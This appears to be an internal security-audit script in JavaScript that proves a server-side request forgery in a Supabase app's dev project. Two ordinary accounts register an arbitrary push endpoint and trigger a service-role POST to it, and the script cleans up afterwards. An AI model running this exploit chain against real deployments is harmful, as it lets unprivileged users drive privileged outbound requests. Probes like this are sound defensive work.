// SECURITY PROBE (dev only): the push-sender SSRF is reachable with NO
// service-role access — two ordinary member accounts are enough.
//
// dev1 (attacker's own account) registers an arbitrary external URL as its
// push endpoint. dev2 (a second account the attacker controls, a co-member)
// assigns dev1 a shopping item — an ordinary client write. That fires
// notify_shopping_assignment -> notifications insert -> push_notification_webhook
// -> push-sender, which (service role, inside Supabase) POSTs to dev1's
// arbitrary URL. The service role is used ONLY to read push_send_runs back
// (RLS zero-policies) and to clean up — never to drive the exploit.
//
// Cleans up every row it creates. Run from repo root.

import { readFileSync } from 'node:fs';
import { createECDH, randomBytes } from 'node:crypto';
import { createClient } from '@supabase/supabase-js';

const DEV_REF = 'iyajwrexifaeqqnkepvy';
const DEV_URL = `https://${DEV_REF}.supabase.co`;
const DEV_PUB = 'sb_publishable_rEN6iJin-cezdCfn705_8A_Z5iXShzT';
const SHARED_LIST = 'da890481-e5b8-4441-8aa8-6fe51086a3f3'; // list in experience a219c67e, dev1+dev2 members

const env = {};
for (const line of readFileSync('.env.audit', 'utf8').split(/\r?\n/)) {
  const m = line.match(/^\s*([A-Z_0-9]+)\s*=\s*(.*?)\s*$/);
  if (m) env[m[1]] = m[2].replace(/^["']|["']$/g, '');
}

const b64url = (b) => b.toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const ecdh = createECDH('prime256v1');
ecdh.generateKeys();
const KEYS = { p256dh: b64url(ecdh.getPublicKey()), auth: b64url(randomBytes(16)) };
const SSRF_ENDPOINT = `https://example.com/trippy-ssrf-client-${randomBytes(4).toString('hex')}`;
const ITEM_NAME = `[ssrf-probe] ${randomBytes(3).toString('hex')}`;

const admin = createClient(DEV_URL, env.SUPABASE_SERVICE_ROLE_DEV, { auth: { persistSession: false } });
async function signIn(n) {
  const c = createClient(DEV_URL, DEV_PUB, { auth: { persistSession: false } });
  const { data, error } = await c.auth.signInWithPassword({
    email: env[`DEV_USER_${n}_EMAIL`],
    password: env[`DEV_USER_${n}_PASSWORD`],
  });
  if (error) throw new Error(`sign-in ${n}: ${error.message}`);
  return { c, id: data.user.id, email: data.user.email };
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const u1 = await signIn(1);
const u2 = await signIn(2);
console.log(`attacker accounts: ${u1.email} (endpoint holder), ${u2.email} (actor)`);

let itemId = null;
let notifId = null;
try {
  await u1.c.rpc('register_push_token', { p_platform: 'web', p_token: SSRF_ENDPOINT, p_keys: KEYS });
  console.log(`dev1 registered arbitrary endpoint ${SSRF_ENDPOINT}`);

  // dev2, an ordinary member, assigns dev1 a shopping item — a pure client write.
  const { data: item, error: itemErr } = await u2.c
    .from('shopping_items')
    .insert({ list_id: SHARED_LIST, name: ITEM_NAME, assigned_to: u1.id, added_by: u2.id })
    .select('id')
    .single();
  if (itemErr) throw new Error(`shopping_items insert (client): ${itemErr.message}`);
  itemId = item.id;
  console.log(`dev2 assigned dev1 a shopping item (client write): item=${itemId}`);

  await sleep(9000);

  const { data: notes } = await admin
    .from('notifications')
    .select('id, recipient_id, body')
    .eq('recipient_id', u1.id)
    .like('body', '%' + ITEM_NAME + '%');
  notifId = notes?.[0]?.id ?? null;
  console.log(`notification created for dev1 by the client action: ${JSON.stringify(notes)}`);

  if (notifId) {
    const { data: runs } = await admin
      .from('push_send_runs')
      .select('outcome, tokens_attempted, delivered, pruned, detail')
      .eq('notification_id', notifId);
    console.log(`push_send_runs: ${JSON.stringify(runs, null, 2)}`);
    const run = (runs ?? [])[0];
    const connected = run && (run.delivered > 0 || run.pruned > 0 || (run.detail && /\b\d{3}\b/.test(run.detail)));
    console.log(
      connected
        ? '>>> CLIENT-ONLY SSRF CONFIRMED: an ordinary member action drove a service-role outbound POST to the attacker-chosen host.'
        : '>>> notification created but no captured HTTP response (see detail).',
    );
  }
} finally {
  if (itemId) await u2.c.from('shopping_items').delete().eq('id', itemId);
  await u1.c.from('device_push_tokens').delete().eq('token', SSRF_ENDPOINT);
  if (notifId) {
    await admin.from('notifications').delete().eq('id', notifId);
    await admin.from('push_send_runs').delete().eq('notification_id', notifId);
  }
  await admin.from('notifications').delete().like('body', '%' + ITEM_NAME + '%');
  await u1.c.auth.signOut();
  await u2.c.auth.signOut();
  console.log('cleanup done');
}
